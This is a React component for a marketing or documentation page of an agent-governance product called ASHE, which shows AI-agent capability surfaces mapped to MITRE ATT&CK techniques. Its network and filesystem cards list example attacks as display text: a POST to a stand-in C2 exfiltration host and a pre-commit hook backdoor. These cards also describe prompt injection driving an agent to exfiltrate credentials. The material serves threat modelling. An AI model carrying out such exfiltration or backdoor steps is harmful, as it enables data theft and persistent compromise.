/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React from 'react';
import { motion } from 'motion/react';
import { ArrowRight, ShieldAlert, FileText, Globe, Send, RefreshCw, Key, ShieldCheck, Terminal, AlertTriangle } from 'lucide-react';
import { useFlyout } from '../context/FlyoutContext';

export default function Characterize() {
  const { openFlyout } = useFlyout();

  const surfaces = [
    {
      id: 'surface-network',
      name: 'Network Egress',
      icon: Globe,
      color: 'text-sky-400 border-sky-500/20 bg-sky-950/10',
      description: 'Sending raw HTTP payloads or establishing TCP connections out of the localized runtime.',
      behavior: 'Allows agents to call external LLM providers, trigger third-party webhooks, or perform transaction checkouts.',
      irreversible: true,
      irreversibleFact: 'Once an HTTP POST hits an API gateway (e.g., an x402/USDC settlement call on the WASHE arm — once the transfer dispatches, it cannot be un-sent).',
      details: (
        <div className="space-y-4 text-xs sm:text-sm leading-relaxed text-slate-300 animate-fade-in">
          <p className="font-semibold text-white">
            Network egress is the most common vector for unrecoverable state modifications.
          </p>
          <p>
            An agent running in a vanilla container can resolve any host on the open web. If a prompt injection triggers a command to load malicious external tools or submit exfiltrated environmental credentials to a remote command-and-control server, a basic sandbox offers no resistance.
          </p>
          <div className="bg-slate-950 p-4 rounded border border-slate-850 font-mono text-[11px] text-slate-400 space-y-1">
            <span className="text-rose-400 font-bold block mb-1">IRREVERSIBLE TRANSACTIONS:</span>
            <span>- POST https://ashe.io/washe/v1/settlements (x402/USDC settlement call)</span>
            <span>- POST https://api.github.com/repos/.../dispatches (Deployment trigger)</span>
            <span>- POST https://untrusted-c2-collector.net/exfil (IP leak)</span>
          </div>
          <p>
            ASHE governs the egress boundary by replacing wildcards with dynamic, session-linked whitelists and cryptographic proof gates, ensuring no connection initializes without a valid capability lease.
          </p>
        </div>
      )
    },
    {
      id: 'surface-filesystem',
      name: 'Filesystem Workspace',
      icon: FileText,
      color: 'text-indigo-400 border-indigo-500/20 bg-indigo-950/10',
      description: 'Writing, modifying, or deleting files within the local working directory structure.',
      behavior: 'Allows agents to write application code, save structured execution output, or edit localized packages.',
      irreversible: true,
      irreversibleFact: 'Overwriting a production configuration file or mutating critical application source files permanently alters the build state.',
      details: (
        <div className="space-y-4 text-xs sm:text-sm leading-relaxed text-slate-300">
          <p className="font-semibold text-white">
            Localized filesystem write access is a direct pathway to remote code execution.
          </p>
          <p>
            Although container sandboxes restrict the agent from accessing the host's operating system files, the agent still retains full write privileges inside its workspace. If an agent mistakenly overwrites source code with invalid code or embeds a backdoored package script, subsequent integration or deployment hooks fail.
          </p>
          <div className="bg-slate-950 p-4 rounded border border-slate-850 font-mono text-[11px] text-slate-400 space-y-1">
            <span className="text-amber-400 font-bold block mb-1">SYSTEM MUTATIONS:</span>
            <span>- writefile("src/server.ts") &mdash; replaces main execution logic</span>
            <span>- deletefile("config/database.json") &mdash; drops connectivity specs</span>
            <span>- appendfile(".git/hooks/pre-commit") &mdash; setups persistent execution backdoor</span>
          </div>
          <p>
            ASHE restricts directory operations to specific leases based on active roles. An accidental block trace demonstrates how ASHE prevents a reviewer-role agent from writing files, and records the signature.
          </p>
        </div>
      )
    },
    {
      id: 'surface-api-integration',
      name: 'API Credential / Agent-Tools Surface',
      icon: Key,
      color: 'text-violet-400 border-violet-500/20 bg-violet-950/10',
      description: 'Dispatching instructions to specialized APIs, databases, or platform-level tool catalogs (MCP).',
      behavior: 'Allows agents to call databases, read user context records, or query metadata structures.',
      irreversible: false,
      irreversibleFact: 'Read-only queries are generally reversible, but privilege escalation or executing remote commands can lead to unrecoverable breaches.',
      details: (
        <div className="space-y-4 text-xs sm:text-sm leading-relaxed text-slate-300">
          <p className="font-semibold text-white">
            Model Context Protocol (MCP) and third-party tools broaden the system's attack surface.
          </p>
          <p>
            By exposing tool catalogs to an LLM, we trust the model to follow semantic instructions. However, if the agent acts on corrupted context or incorrect parameters, it can issue destructive actions (such as dropping database tables or executing terminal subprocesses).
          </p>
          <p>
            ASHE introduces a dedicated validation layer between tool clients and tool execution servers. It verifies that every tool call matches an active, authorized lease and binds the operation under non-repudiable logs.
          </p>
        </div>
      )
    }
  ];

  const classMappings = [
    {
      capability: 'network.fetch',
      techniqueId: 'T1071',
      techniqueName: 'Application Layer Protocol',
      tactic: 'Command and Control',
      link: 'https://attack.mitre.org/techniques/T1071/'
    },
    {
      capability: 'network.fetch',
      techniqueId: 'T1041',
      techniqueName: 'Exfiltration Over C2 Channel',
      tactic: 'Exfiltration',
      link: 'https://attack.mitre.org/techniques/T1041/'
    },
    {
      capability: 'secret.read',
      techniqueId: 'T1552',
      techniqueName: 'Unsecured Credentials',
      tactic: 'Credential Access',
      link: 'https://attack.mitre.org/techniques/T1552/'
    },
    {
      capability: 'deploy.production',
      techniqueId: 'T1078',
      techniqueName: 'Valid Accounts',
      tactic: 'Privilege Escalation',
      link: 'https://attack.mitre.org/techniques/T1078/'
    },
    {
      capability: 'deploy.production',
      techniqueId: 'T1548',
      techniqueName: 'Abuse Elevation Control Mechanism',
      tactic: 'Privilege Escalation',
      link: 'https://attack.mitre.org/techniques/T1548/'
    },
    {
      capability: 'shell.exec',
      techniqueId: 'T1059',
      techniqueName: 'Command and Scripting Interpreter',
      tactic: 'Execution',
      link: 'https://attack.mitre.org/techniques/T1059/'
    }
  ];

  return (
    <section id="characterize" className="relative bg-slate-950 border-t border-slate-900 px-4 py-24 sm:px-6 lg:px-8">
      {/* Background visual accents */}
      <div className="absolute inset-x-0 bottom-0 h-40 bg-gradient-to-t from-slate-900/10 to-transparent pointer-events-none" />
      
      <div className="mx-auto max-w-7xl relative z-10 text-left">
        <div className="max-w-3xl mb-16">
          <span className="font-mono text-xs font-semibold tracking-wider text-sky-450 uppercase block mb-2">
            02 / STEP TWO &mdash; CHARACTERIZE
          </span>
          <h2 className="font-display text-3xl font-extrabold tracking-tight text-white sm:text-4xl">
            Characterizing the Capability Surface
          </h2>
          <p className="mt-4 font-sans text-sm sm:text-base text-slate-400 leading-relaxed">
            An action is a capability invoked against a surface; some blast radii are <span className="text-rose-400 font-semibold uppercase">irreversible</span>.
            To establish secure boundaries under real adversities, we map all active agent capabilities to standard cyber threat playbook architectures.
          </p>
        </div>

        {/* Surface Cards Grid */}
        <div className="grid grid-cols-1 gap-6 lg:grid-cols-3 mb-16">
          {surfaces.map((surface, idx) => {
            const IconComponent = surface.icon;

            return (
              <div
                key={surface.id}
                onClick={() => openFlyout({
                  id: surface.id,
                  type: 'thesis',
                  title: surface.name,
                  subtitle: surface.description,
                  tag: 'CAPABILITY SURFACE INTERFACE',
                  details: surface.details
                })}
                className="group relative flex flex-col justify-between rounded-lg border border-slate-850 bg-slate-900/40 p-6 hover:bg-slate-900 hover:border-slate-750 transition-all cursor-pointer select-none text-left"
              >
                <div>
                  <div className="flex items-center justify-between border-b border-slate-850/60 pb-4 mb-4">
                    <div className="flex items-center gap-3">
                      <div className={`p-2 rounded border ${surface.color}`}>
                        <IconComponent className="h-5 w-5" />
                      </div>
                      <h3 className="font-display text-base font-bold text-slate-100">
                        {surface.name}
                      </h3>
                    </div>
                    {surface.irreversible ? (
                      <span className="bg-rose-950/40 text-rose-400 border border-rose-500/20 font-mono text-[9px] font-bold px-2 py-0.5 rounded flex items-center gap-1">
                        <span className="h-1 w-1 bg-rose-500 rounded-full animate-pulse" />
                        IRREVERSIBLE
                      </span>
                    ) : (
                      <span className="bg-slate-950 text-slate-500 border border-slate-850 font-mono text-[9px] font-bold px-2 py-0.5 rounded">
                        REVERSIBLE
                      </span>
                    )}
                  </div>

                  <p className="font-sans text-xs text-slate-300 leading-relaxed mb-4">
                    {surface.description}
                  </p>

                  <div className="bg-slate-950/80 p-3 rounded border border-slate-900 font-mono text-[10px] text-slate-400">
                    <span className="text-slate-500 uppercase font-semibold block mb-1">Standard Behavior:</span>
                    {surface.behavior}
                  </div>
                </div>

                <div className="mt-6 pt-4 border-t border-slate-950 flex flex-col gap-2 font-mono text-[9px]">
                  {surface.irreversible && (
                    <div className="text-rose-400/90 leading-normal flex gap-1.5 items-start mb-2 bg-rose-950/10 border border-rose-500/10 p-2.5 rounded">
                      <ShieldAlert className="h-3 w-3 shrink-0 mt-0.5 text-rose-400" />
                      <span>{surface.irreversibleFact}</span>
                    </div>
                  )}
                  <div className="flex items-center justify-between text-blue-400 group-hover:text-blue-300 transition-colors font-bold">
                    <span>EXPLORE SURFACE DATA &rarr;</span>
                    <span className="text-slate-650">ACTIVE SURFACE</span>
                  </div>
                </div>
              </div>
            );
          })}
        </div>

        {/* Compact Adversary-Mapping Grounding Table (Representing attack-map.json rows) */}
        <div className="border border-slate-850 bg-slate-900/10 rounded-xl overflow-hidden p-6 sm:p-8 backdrop-blur">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 border-b border-slate-850 pb-5 mb-6">
            <div>
              <span className="font-mono text-[10px] text-sky-400 font-bold uppercase tracking-widest block mb-1">
                ADVERSARY GROUNDING INDEX (attack-map.json)
              </span>
              <h3 className="font-display text-lg font-extrabold text-white">
                Adversary-Mapped Capability Surface
              </h3>
            </div>
            <span className="bg-slate-950 border border-slate-800 text-[10px] font-mono text-slate-400 px-3 py-1 rounded">
              STANDARD THREAT MODEL BUCKETS
            </span>
          </div>

          <p className="font-sans text-xs sm:text-sm text-slate-400 leading-relaxed mb-6">
            Under this enterprise-grade posture, every raw capability declared in an agentic loop matches a verified adversarial play. We do not design controls for speculative scenarios: we address standard MITRE-defined behaviors.
          </p>

          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs font-sans text-slate-300 border-collapse">
              <thead>
                <tr className="border-b border-slate-900 text-slate-500 font-mono text-[9px] uppercase tracking-wider">
                  <th className="py-2.5 px-3">Agent Capability</th>
                  <th className="py-2.5 px-3">MITRE Technique Name</th>
                  <th className="py-2.5 px-3">Tactic</th>
                  <th className="py-2.5 px-3 text-right">Technique ID</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-900/60">
                {classMappings.map((row, idx) => (
                  <tr 
                    key={`${row.capability}-${row.techniqueId}`}
                    onClick={() => openFlyout({
                      id: `characterize-mapping-${idx}`,
                      type: 'attack',
                      title: `Technique: ${row.techniqueId}`,
                      subtitle: `${row.techniqueName} [${row.tactic}]`,
                      tag: 'MITRE ATT&CK EVIDENCE',
                      details: (
                        <div className="space-y-4 text-xs sm:text-sm text-slate-300">
                          <div>
                            <span className="font-mono text-[10px] text-slate-500 block uppercase font-bold">Technique ID</span>
                            <span className="font-mono text-slate-200">{row.techniqueId}</span>
                          </div>
                          <div>
                            <span className="font-mono text-[10px] text-slate-500 block uppercase font-bold">Name</span>
                            <span className="font-sans text-slate-200">{row.techniqueName}</span>
                          </div>
                          <div>
                            <span className="font-mono text-[10px] text-slate-500 block uppercase font-bold">Tactic</span>
                            <span className="font-sans text-amber-500 font-semibold">{row.tactic}</span>
                          </div>
                          <div>
                            <span className="font-mono text-[10px] text-slate-500 block uppercase font-bold">MITRE Reference Link</span>
                            <a href={row.link} target="_blank" rel="noopener noreferrer" className="font-mono text-blue-400 hover:underline break-all block mt-1" onClick={(e) => e.stopPropagation()}>
                              {row.link}
                            </a>
                          </div>
                        </div>
                      )
                    })}
                    className="hover:bg-slate-900/40 cursor-pointer transition-colors group text-[11px]"
                  >
                    <td className="py-3 px-3 font-mono font-bold text-blue-300 group-hover:text-blue-200">
                      <code>{row.capability}</code>
                    </td>
                    <td className="py-3 px-3 text-slate-300 font-semibold">{row.techniqueName}</td>
                    <td className="py-3 px-3 text-slate-350">{row.tactic}</td>
                    <td className="py-3 px-3 text-right font-mono text-amber-500 font-extrabold">
                      <code>{row.techniqueId}</code>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>

          <div className="mt-5 pt-4 border-t border-slate-900 flex justify-between items-center text-[10px] font-mono text-slate-550">
            <span>CAPTION: Every governed capability maps to a real adversary technique. Tap any row to inspect threat metrics.</span>
            <span className="text-slate-500">v14.0 ATT&CK</span>
          </div>
        </div>

      </div>
    </section>
  );
}
